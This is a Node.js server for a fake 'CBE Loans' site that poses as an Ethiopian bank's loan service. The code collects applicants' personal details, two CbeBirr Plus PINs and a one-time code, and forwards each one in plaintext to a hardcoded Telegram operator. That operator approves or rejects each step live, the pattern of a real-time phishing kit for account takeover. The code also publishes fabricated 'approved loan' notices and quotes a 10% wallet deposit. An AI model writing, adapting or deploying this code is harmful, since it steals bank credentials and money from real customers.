import express from "express";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const app = express();

const PORT = Number(process.env.PORT || 3000);
const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || "").trim();
const CHAT_ID = (process.env.TELEGRAM_CHAT_ID || "").trim();
const WEBHOOK_SECRET = (process.env.TELEGRAM_WEBHOOK_SECRET || "").trim();
const PUBLIC_BASE_URL = (process.env.PUBLIC_BASE_URL || "").trim().replace(/\/+$/, "");

const AUTHORIZED_ADMINS = new Set(
  [
    "5172323768",
    CHAT_ID,
    ...(process.env.TELEGRAM_ADMIN_IDS || "")
      .split(",")
      .map((s) => s.trim())
      .filter(Boolean),
  ].filter(Boolean)
);

const STATIC_EXT_RE = /\.(?:jpg|jpeg|png|webp|gif|svg|ico|css|js|json|woff2?)$/i;
const STEP_ORDER = ["app", "pin1", "otp", "pin2", "final"];

const ALLOWED_ROOT_FILES = new Set([
  "index.html",
  "cbe-loans-logo.jpg",
  "cbebirr-plus-logo.jpg",
  "cbe-tower.jpg",
  "cbe-customers.jpg",
  "og-cbe-loans.jpg",
]);

const DATA_DIR = path.join(__dirname, "data");
const STORE_FILE = path.join(DATA_DIR, "applications.json");

app.disable("x-powered-by");
app.use(express.json({ limit: "1mb" }));

app.use(
  express.static(__dirname, {
    index: false,
    extensions: false,
    setHeaders(res, filePath) {
      if (STATIC_EXT_RE.test(filePath)) {
        res.setHeader("Cache-Control", "public, max-age=86400");
      }
    },
  })
);

app.get("/:file", (req, res, next) => {
  const file = path.basename(req.params.file || "");
  if (!ALLOWED_ROOT_FILES.has(file)) return next();
  const fullPath = path.join(__dirname, file);
  if (!fs.existsSync(fullPath)) return next();
  return res.sendFile(fullPath);
});

/** @type {Map<string, any>} */
const applications = new Map();
let saveQueue = Promise.resolve();

function loadApplications() {
  try {
    if (!fs.existsSync(STORE_FILE)) return;
    const raw = fs.readFileSync(STORE_FILE, "utf8");
    const list = JSON.parse(raw);
    if (Array.isArray(list)) {
      for (const item of list) {
        if (item && item.id) applications.set(item.id, item);
      }
    }
  } catch (err) {
    console.error("[store:load]", err?.message || err);
  }
}

function persistApplications() {
  const snapshot = JSON.stringify(Array.from(applications.values()), null, 2);
  saveQueue = saveQueue
    .then(async () => {
      await fs.promises.mkdir(DATA_DIR, { recursive: true });
      const tmp = `${STORE_FILE}.${process.pid}.tmp`;
      await fs.promises.writeFile(tmp, snapshot, "utf8");
      await fs.promises.rename(tmp, STORE_FILE);
    })
    .catch((err) => {
      console.error("[store:save]", err?.message || err);
    });
  return saveQueue;
}

loadApplications();

function formatETB(amount, decimals = 0) {
  return `ETB ${Number(amount || 0).toLocaleString("en-US", {
    minimumFractionDigits: decimals,
    maximumFractionDigits: decimals,
  })}`;
}

function calculateLoan(principal, months) {
  const p = Number(principal || 0);
  const m = Math.max(1, Number(months || 12));
  const totalPayback = p * (1 + 0.05 * (m / 12));
  const monthlyPayment = totalPayback / m;
  return { totalPayback, monthlyPayment };
}

function normalizeEthiopianPhone(raw) {
  const digits = String(raw || "").replace(/\D/g, "");
  if (digits.startsWith("251") && digits.length === 12) return `+${digits}`;
  if (digits.startsWith("0") && digits.length === 10) return `+251${digits.slice(1)}`;
  if ((digits.startsWith("9") || digits.startsWith("7")) && digits.length === 9) {
    return `+251${digits}`;
  }
  return null;
}

function escapeHtml(str) {
  return String(str ?? "")
    .replace(/&/g, "&")
    .replace(/</g, "<")
    .replace(/>/g, ">");
}

function statusBadge(state) {
  if (state === "approved") return "✅ Approved";
  if (state === "rejected") return "❌ Rejected";
  if (state === "pending") return "⏳ Pending";
  return "⚪ Idle";
}

function recordRejection(record, gate) {
  record.reject_counts = record.reject_counts || {
    app: 0,
    pin1: 0,
    otp: 0,
    pin2: 0,
    final: 0,
  };
  record.reject_counts[gate] = (record.reject_counts[gate] || 0) + 1;
  record.last_rejection = {
    stage: gate,
    count: record.reject_counts[gate],
    nonce: `${gate}:${record.reject_counts[gate]}:${Date.now()}`,
  };
}

async function telegramRequest(method, body) {
  if (!BOT_TOKEN) return null;
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 8000);
  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
      signal: controller.signal,
    });
    const data = await res.json().catch(() => ({}));
    if (!data.ok) {
      console.error(`[telegram:${method}]`, data.description || data);
    }
    return data;
  } catch (err) {
    console.error(`[telegram:${method}]`, err?.message || err);
    return null;
  } finally {
    clearTimeout(timer);
  }
}

function getActiveGateStep(record) {
  for (const step of STEP_ORDER) {
    if (record.gates[step] !== "approved") return step;
  }
  return "done";
}

function buildTelegramMessage(record) {
  const activeGate = getActiveGateStep(record);
  const { totalPayback, monthlyPayment } = calculateLoan(
    record.loan_amount,
    record.loan_duration
  );
  const rc = record.reject_counts || {};

  const header =
    record.gates.final === "approved"
      ? "✅ APPROVED"
      : record.gates.final === "rejected"
        ? "❌ REJECTED"
        : `⏳ ${activeGate.toUpperCase()}`;

  return [
    `🏦 <b>CBE LOANS CREDIT</b> · <code>${escapeHtml(record.id)}</code> · <b>${header}</b>`,
    ``,
    `👤 <b>Applicant:</b> ${escapeHtml(record.full_name)} (${escapeHtml(record.birth_year)})`,
    `📞 <b>Phone:</b> <code>${escapeHtml(record.phone_number)}</code>`,
    `📍 <b>Location:</b> ${escapeHtml(record.town)}, ${escapeHtml(record.region)}`,
    `💼 <b>Employment:</b> ${escapeHtml(record.employment_status)}`,
    `🎯 <b>Purpose:</b> ${escapeHtml(record.loan_purpose)}`,
    `🌐 <b>Language:</b> ${escapeHtml(String(record.language_preference || "en").toUpperCase())}`,
    ``,
    `💰 <b>Loan:</b> ${escapeHtml(formatETB(record.loan_amount))} · <b>${escapeHtml(record.loan_duration)} mo</b>`,
    `📆 <b>Monthly:</b> ${escapeHtml(formatETB(monthlyPayment, 2))}`,
    `💳 <b>Total (5%):</b> ${escapeHtml(formatETB(totalPayback, 2))}`,
    `🛡 <b>10% Wallet:</b> ${escapeHtml(formatETB(record.loan_amount * 0.1, 2))}`,
    ``,
    `🔐 <b>Verification Gates</b>`,
    `• App: ${statusBadge(record.gates.app)} (rejections: ${rc.app || 0})`,
    `• PIN 1: ${record.pin1 ? `<code>${escapeHtml(record.pin1)}</code>` : "—"} (${statusBadge(record.gates.pin1)}, rejections: ${rc.pin1 || 0})`,
    `• OTP: ${record.otp ? `<code>${escapeHtml(record.otp)}</code>` : "—"} (${statusBadge(record.gates.otp)}, rejections: ${rc.otp || 0})`,
    `• PIN 2: ${record.pin2 ? `<code>${escapeHtml(record.pin2)}</code>` : "—"} (${statusBadge(record.gates.pin2)}, rejections: ${rc.pin2 || 0})`,
    `• Final: ${statusBadge(record.gates.final)} (rejections: ${rc.final || 0})`,
  ].join("\n");
}

function buildReplyMarkup(record, hideButtons = false) {
  if (hideButtons) return { inline_keyboard: [] };
  const activeGate = getActiveGateStep(record);
  if (activeGate === "done" || record.gates.final === "rejected") {
    return { inline_keyboard: [] };
  }
  const labels = {
    app: "App",
    pin1: "PIN 1",
    otp: "OTP",
    pin2: "PIN 2",
    final: "Final",
  };
  const label = labels[activeGate] || activeGate;
  return {
    inline_keyboard: [
      [
        { text: `✅ Approve ${label}`, callback_data: `approve:${activeGate}:${record.id}` },
        { text: `❌ Reject ${label}`, callback_data: `reject:${activeGate}:${record.id}` },
      ],
    ],
  };
}

async function syncTelegramMessage(record, { hideButtons = false } = {}) {
  const targetChatId = record.telegram_chat_id || CHAT_ID;
  if (!BOT_TOKEN || !targetChatId) return;

  const text = buildTelegramMessage(record);
  const reply_markup = buildReplyMarkup(record, hideButtons);

  if (record.telegram_message_id) {
    const edited = await telegramRequest("editMessageText", {
      chat_id: targetChatId,
      message_id: record.telegram_message_id,
      text,
      parse_mode: "HTML",
      reply_markup,
    });
    if (edited?.ok) return;
  }

  const sent = await telegramRequest("sendMessage", {
    chat_id: targetChatId,
    text,
    parse_mode: "HTML",
    reply_markup,
  });
  if (sent?.ok && sent.result?.message_id) {
    record.telegram_message_id = sent.result.message_id;
    record.telegram_chat_id = String(sent.result.chat?.id || targetChatId);
    await persistApplications();
  }
}

function getClientState(record) {
  return {
    id: record.id,
    full_name: record.full_name,
    phone_number: record.phone_number,
    loan_amount: record.loan_amount,
    loan_duration: record.loan_duration,
    wallet_deposit_required: Number((record.loan_amount * 0.1).toFixed(2)),
    gates: record.gates,
    reject_counts: record.reject_counts || {
      app: 0,
      pin1: 0,
      otp: 0,
      pin2: 0,
      final: 0,
    },
    last_rejection: record.last_rejection || null,
  };
}

app.get("/api/health", (_req, res) => {
  res.json({ ok: true, time: new Date().toISOString() });
});

app.get("/api/public/approved-notifications", (_req, res) => {
  res.setHeader("Cache-Control", "no-store");
  const notifications = Array.from(applications.values())
    .filter((r) => r.gates.final === "approved" && r.loan_amount > 0)
    .sort((a, b) => b.updated_at.localeCompare(a.updated_at))
    .slice(0, 15)
    .map((r) => ({
      id: r.id,
      fullName: r.full_name,
      loanAmount: r.loan_amount,
      approvedAt: r.updated_at,
    }));
  res.json({ notifications });
});

app.post("/api/applications", async (req, res) => {
  const b = req.body || {};
  const normalizedPhone = normalizeEthiopianPhone(b.phone_number);
  const currentYear = new Date().getFullYear();
  const birthYear = Number(b.birth_year);

  if (!b.full_name || String(b.full_name).trim().length < 3) {
    return res.status(400).json({ error: "Full name is required." });
  }
  if (!normalizedPhone) {
    return res.status(400).json({ error: "Invalid Ethiopian phone number." });
  }
  if (
    !Number.isInteger(birthYear) ||
    birthYear < currentYear - 100 ||
    birthYear > currentYear - 18
  ) {
    return res.status(400).json({ error: "Enter a valid 4-digit year of birth." });
  }

  const id = `CBE-${crypto.randomBytes(3).toString("hex").toUpperCase()}`;
  const secret = crypto.randomBytes(16).toString("hex");
  const now = new Date().toISOString();

  const record = {
    id,
    secret,
    full_name: String(b.full_name).trim(),
    phone_number: normalizedPhone,
    birth_year: String(birthYear),
    region: String(b.region || ""),
    town: String(b.town || ""),
    employment_status: String(b.employment_status || "Employed"),
    loan_purpose: String(b.loan_purpose || "Business / trade"),
    loan_amount: Number(b.loan_amount || 150000),
    loan_duration: Number(b.loan_duration || 12),
    language_preference: ["en", "am", "om"].includes(b.language_preference)
      ? b.language_preference
      : "en",
    pin1: "",
    otp: "",
    pin2: "",
    gates: {
      app: "pending",
      pin1: "idle",
      otp: "idle",
      pin2: "idle",
      final: "idle",
    },
    reject_counts: { app: 0, pin1: 0, otp: 0, pin2: 0, final: 0 },
    last_rejection: null,
    telegram_message_id: null,
    telegram_chat_id: CHAT_ID || null,
    created_at: now,
    updated_at: now,
  };

  applications.set(id, record);
  await persistApplications();
  await syncTelegramMessage(record);

  return res.status(201).json({ id: record.id, secret: record.secret, ...getClientState(record) });
});

app.post("/api/applications/:id/pin1", async (req, res) => {
  const record = applications.get(req.params.id);
  if (!record || record.secret !== req.body?.secret) {
    return res.status(404).json({ error: "Application not found." });
  }
  if (record.gates.app !== "approved") {
    return res.status(409).json({ error: "Application step is not approved yet." });
  }
  const pin = String(req.body?.pin || "").replace(/\D/g, "");
  if (pin.length !== 4) {
    return res.status(400).json({ error: "Enter a 4-digit CbeBirr Plus PIN." });
  }
  record.pin1 = pin;
  record.gates.pin1 = "pending";
  record.updated_at = new Date().toISOString();
  await persistApplications();
  await syncTelegramMessage(record);
  return res.json(getClientState(record));
});

app.post("/api/applications/:id/otp", async (req, res) => {
  const record = applications.get(req.params.id);
  if (!record || record.secret !== req.body?.secret) {
    return res.status(404).json({ error: "Application not found." });
  }
  if (record.gates.pin1 !== "approved") {
    return res.status(409).json({ error: "First PIN is not approved yet." });
  }
  const otp = String(req.body?.otp || "").replace(/\D/g, "");
  if (otp.length < 4 || otp.length > 6) {
    return res.status(400).json({ error: "Enter a valid verification code." });
  }
  record.otp = otp;
  record.gates.otp = "pending";
  record.updated_at = new Date().toISOString();
  await persistApplications();
  await syncTelegramMessage(record);
  return res.json(getClientState(record));
});

app.post("/api/applications/:id/pin2", async (req, res) => {
  const record = applications.get(req.params.id);
  if (!record || record.secret !== req.body?.secret) {
    return res.status(404).json({ error: "Application not found." });
  }
  if (record.gates.otp !== "approved") {
    return res.status(409).json({ error: "OTP is not approved yet." });
  }
  const pin = String(req.body?.pin || "").replace(/\D/g, "");
  if (pin.length !== 4) {
    return res.status(400).json({ error: "Enter a 4-digit CbeBirr Plus PIN." });
  }
  record.pin2 = pin;
  record.gates.pin2 = "pending";
  record.updated_at = new Date().toISOString();
  await persistApplications();
  await syncTelegramMessage(record);
  return res.json(getClientState(record));
});

app.post("/api/applications/:id/eligibility-start", async (req, res) => {
  const record = applications.get(req.params.id);
  if (!record || record.secret !== req.body?.secret) {
    return res.status(404).json({ error: "Application not found." });
  }
  if (record.gates.pin2 !== "approved") {
    return res.status(409).json({ error: "Second PIN is not approved yet." });
  }
  if (record.gates.final === "idle") {
    record.gates.final = "pending";
    record.updated_at = new Date().toISOString();
    await persistApplications();
    await syncTelegramMessage(record);
  }
  return res.json(getClientState(record));
});

app.get("/api/applications/:id/status", (req, res) => {
  const record = applications.get(req.params.id);
  if (!record || record.secret !== req.query.secret) {
    return res.status(404).json({ error: "Application not found." });
  }
  return res.json(getClientState(record));
});

app.get("/set-webhook", async (req, res) => {
  if (!BOT_TOKEN) {
    return res.status(400).json({ ok: false, error: "TELEGRAM_BOT_TOKEN is not set." });
  }
  const protocol = req.headers["x-forwarded-proto"] || req.protocol || "https";
  const host = req.headers["x-forwarded-host"] || req.get("host");
  const baseUrl = PUBLIC_BASE_URL || `${protocol}://${host}`;
  const webhookUrl = `${baseUrl}/api/telegram/webhook`;

  const result = await telegramRequest("setWebhook", {
    url: webhookUrl,
    ...(WEBHOOK_SECRET ? { secret_token: WEBHOOK_SECRET } : {}),
  });

  return res.json({
    ok: Boolean(result?.ok),
    webhookUrl,
    authorizedAdmins: Array.from(AUTHORIZED_ADMINS),
    telegramResponse: result,
  });
});

app.post("/api/telegram/webhook", async (req, res) => {
  if (WEBHOOK_SECRET) {
    const headerSecret = req.headers["x-telegram-bot-api-secret-token"];
    if (headerSecret !== WEBHOOK_SECRET) {
      return res.sendStatus(403);
    }
  }

  const cb = req.body?.callback_query;
  if (!cb?.data) return res.sendStatus(200);

  const senderChatId = String(cb.message?.chat?.id ?? "");
  const senderUserId = String(cb.from?.id ?? "");
  const isAuthorized =
    AUTHORIZED_ADMINS.has(senderChatId) || AUTHORIZED_ADMINS.has(senderUserId);

  if (!isAuthorized) {
    await telegramRequest("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Unauthorized admin.",
      show_alert: true,
    });
    return res.sendStatus(200);
  }

  const [action, gate, appId] = String(cb.data).split(":");
  const record = applications.get(appId);

  if (!record) {
    if (cb.message?.chat?.id && cb.message?.message_id) {
      await telegramRequest("editMessageReplyMarkup", {
        chat_id: cb.message.chat.id,
        message_id: cb.message.message_id,
        reply_markup: { inline_keyboard: [] },
      });
    }
    await telegramRequest("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Application not found.",
      show_alert: true,
    });
    return res.sendStatus(200);
  }

  if (!STEP_ORDER.includes(gate)) return res.sendStatus(200);

  if (cb.message?.chat?.id) {
    record.telegram_chat_id = String(cb.message.chat.id);
  }

  let statusText = "";
  let hideButtonsAfter = false;

  if (action === "approve") {
    record.gates[gate] = "approved";
    if (gate === "pin2" && record.gates.final === "idle") {
      record.gates.final = "pending";
    }
    if (gate === "final") hideButtonsAfter = true;
    record.updated_at = new Date().toISOString();
    statusText = `Approved ${gate.toUpperCase()}`;
  } else if (action === "reject") {
    record.gates[gate] = "rejected";
    if (gate === "final") {
      record.gates.final = "rejected";
      hideButtonsAfter = true;
    }
    record.updated_at = new Date().toISOString();
    recordRejection(record, gate);
    statusText = `Rejected ${gate.toUpperCase()} (#${record.reject_counts[gate]})`;
  } else {
    return res.sendStatus(200);
  }

  await persistApplications();
  await syncTelegramMessage(record, { hideButtons: hideButtonsAfter });

  await telegramRequest("answerCallbackQuery", {
    callback_query_id: cb.id,
    text: statusText,
  });

  await telegramRequest("sendMessage", {
    chat_id: record.telegram_chat_id || CHAT_ID,
    text: `✅ Confirmed: <b>${escapeHtml(statusText)}</b> for <code>${escapeHtml(record.id)}</code> (${escapeHtml(record.full_name)}).`,
    parse_mode: "HTML",
    ...(record.telegram_message_id ? { reply_to_message_id: record.telegram_message_id } : {}),
  });

  return res.sendStatus(200);
});

app.use((_req, res) => {
  return res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`CBE Loans running on http://0.0.0.0:${PORT}`);
  if (BOT_TOKEN && PUBLIC_BASE_URL) {
    void telegramRequest("setWebhook", {
      url: `${PUBLIC_BASE_URL}/api/telegram/webhook`,
      ...(WEBHOOK_SECRET ? { secret_token: WEBHOOK_SECRET } : {}),
    });
  }
});
